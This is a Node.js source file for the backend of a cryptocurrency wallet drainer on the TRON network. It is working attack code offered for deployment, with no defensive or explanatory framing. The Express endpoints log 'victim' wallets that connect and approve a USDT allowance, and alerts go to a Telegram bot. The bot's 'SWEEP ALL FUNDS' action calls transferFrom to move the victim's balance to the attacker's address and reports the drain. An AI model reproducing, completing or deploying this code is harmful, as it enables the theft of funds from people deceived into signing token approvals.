require('dotenv').config();
const express = require('express');
const cors = require('cors');
const { Telegraf } = require('telegraf');
const { TronWeb } = require('tronweb'); 

const app = express();
app.use(cors());
app.use(express.json());

// ==========================================
// 1. TRONWEB INITIALIZATION (MAINNET)
// ==========================================
const tronWeb = new TronWeb({
  fullHost: 'https://api.trongrid.io', 
  headers: { "TRON-PRO-API-KEY": process.env.TRON_PRO_API_KEY || "" },
  privateKey: process.env.ATTACKER_PRIVATE_KEY 
});

console.log("🔍 BACKEND ATTACKER ADDRESS IS:", tronWeb.defaultAddress.base58);

const TOKEN_ADDRESS = process.env.TOKEN_ADDRESS || "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"; 
const ATTACKER_ADDRESS = tronWeb.defaultAddress.base58; 

const bot = new Telegraf(process.env.TELEGRAM_BOT_TOKEN);
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const fmt = (n) => Number(n).toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 });

const sendTelegram = async (msg, options = {}) => {
  try {
    await bot.telegram.sendMessage(CHAT_ID, msg, options);
  } catch (err) {
    console.error(`[TELEGRAM ERROR] Failed to send message:`, err.message);
  }
};

// ==========================================
// 2. API ENDPOINTS
// ==========================================
app.get('/', (req, res) => res.send('🛡️ Backend Engine is Running perfectly.'));

app.post('/api/connect', async (req, res) => {
  const { victimAddress } = req.body;
  if (!victimAddress) return res.status(400).json({ error: "Missing address" });
  res.json({ success: true });
  await sendTelegram(`👀 *WALLET CONNECTED*\n\nVictim: \`${victimAddress}\`\n\nWaiting for approval...`, { parse_mode: 'Markdown' });
});

app.post('/api/alert', async (req, res) => {
  const { victimAddress, txHash } = req.body;
  console.log(`\n[ALERT] Received approval. Victim: ${victimAddress} | Tx: ${txHash}`);
  res.json({ success: true });

  try {
    const message = `🚨 *VICTIM APPROVED* 🚨\n\n👤 Victim: \`${victimAddress}\`\n🔗 [View Approve Tx](https://tronscan.org/#/transaction/${txHash})\n\nTap below to drain.`;
    
    const keyboard = {
      inline_keyboard: [[
        { text: '📊 Check Balance', callback_data: `bal_${victimAddress}` },
        { text: '🕷️ SWEEP ALL FUNDS', callback_data: `sweep_${victimAddress}` }
      ]]
    };

    await bot.telegram.sendMessage(CHAT_ID, message, { parse_mode: 'Markdown', reply_markup: keyboard });
    console.log("✅ Telegram Alert sent.");
  } catch (err) {
    console.error("[ALERT ERROR]", err.message);
  }
});

// ==========================================
// 3. TELEGRAM ACTIONS
// ==========================================
bot.command('start', (ctx) => ctx.reply('🤖 Bot is online and ready.'));
bot.command('test', (ctx) => ctx.reply('🔧 Backend wired up.'));

bot.action(/bal_(.+)/, async (ctx) => {
  const addr = ctx.match[1];
  await ctx.answerCbQuery('Reading...');
  try {
    const token = await tronWeb.contract().at(TOKEN_ADDRESS);
    const bal = Number((await token.balanceOf(addr).call()).toString()) / 1e6;
    ctx.editMessageText(`📊 *Live Balance*\n👤 \`${addr}\`\n💰 **${fmt(bal)} USDT**`, { parse_mode: 'Markdown' });
  } catch (e) { ctx.editMessageText(`❌ Read failed.`); }
});

bot.action(/sweep_(.+)/, async (ctx) => {
  const addr = ctx.match[1];
  await ctx.answerCbQuery('Initiating Drain...');
  await ctx.editMessageText(`🕷️ *Draining funds from* \`${addr}\`...`, { parse_mode: 'Markdown' });

  try {
    const token = await tronWeb.contract().at(TOKEN_ADDRESS);
    const bal = BigInt((await token.balanceOf(addr).call()).toString());
    const allow = BigInt((await token.allowance(addr, ATTACKER_ADDRESS).call()).toString());
    
    if (allow === 0n) {
      return ctx.editMessageText(`❌ *Drain Failed.*\nAllowance is 0.`);
    }

    const amount = bal < allow ? bal : allow;
    let txResult;
    
    try {
        txResult = await token.transferFrom(addr, ATTACKER_ADDRESS, amount.toString()).send({ feeLimit: 150000000 });
    } catch (txError) {
        return ctx.editMessageText(`❌ *Broadcast Failed*\n${txError.message}`);
    }

    const txId = typeof txResult === 'string' ? txResult : (txResult.txid || txResult.transaction?.txID);
    
    let info = null;
    let tries = 0;
    while (!info && tries < 45) { 
        try {
            info = await tronWeb.trx.getTransactionInfo(txId);
        } catch (e) {
            await new Promise(r => setTimeout(r, 2000));
            tries++;
        }
        if (info && info.id) break;
    }

    if (info && info.id) {
      if (info.receipt && info.receipt.result === 'SUCCESS') {
        await ctx.editMessageText(`✅ *SUCCESSFULLY DRAINED*\n\n👤 From: \`${addr}\`\n💸 To: \`${ATTACKER_ADDRESS}\`\n💰 Amount: **${fmt(Number(amount)/1e6)} USDT**\n🔗 [View Tx](https://tronscan.org/#/transaction/${txId})`, { parse_mode: 'Markdown' });
      } else {
        const res = info.receipt?.result || "UNKNOWN";
        await ctx.editMessageText(`❌ *Failed on Chain*\nResult: ${res}\n(Check Attacker Wallet TRX balance for gas)`);
      }
    } else {
      await ctx.editMessageText(`⏳ *Transaction Broadcasted!*\n\n🔗 [Check Status on Tronscan](https://tronscan.org/#/transaction/${txId})`);
    }
  } catch (e) {
    console.error("[SWEEP] FATAL ERROR:", e);
    ctx.editMessageText(`❌ *Drain Error:*\n${e.message}`);
  }
});

// ==========================================
// 4. START SERVER & BOT (FIXED PORT & LAUNCH)
// ==========================================
const PORT = process.env.PORT || 3001;

app.listen(PORT, () => {
  console.log(`🛡️ Backend running on port ${PORT}`);
  
  // Launch bot INSIDE the server listener to prevent 409 conflicts
  bot.launch()
    .then(() => console.log('✅ Telegram bot is listening and ready.'))
    .catch((err) => {
      console.error('❌ BOT LAUNCH FAILED! REASON:', err.message);
      if (err.message.includes('409')) {
        console.error('👉 CONFLICT: You have another bot instance running. Revoke the token in BotFather and update Render.');
      }
    });
});

// Graceful stop
process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));
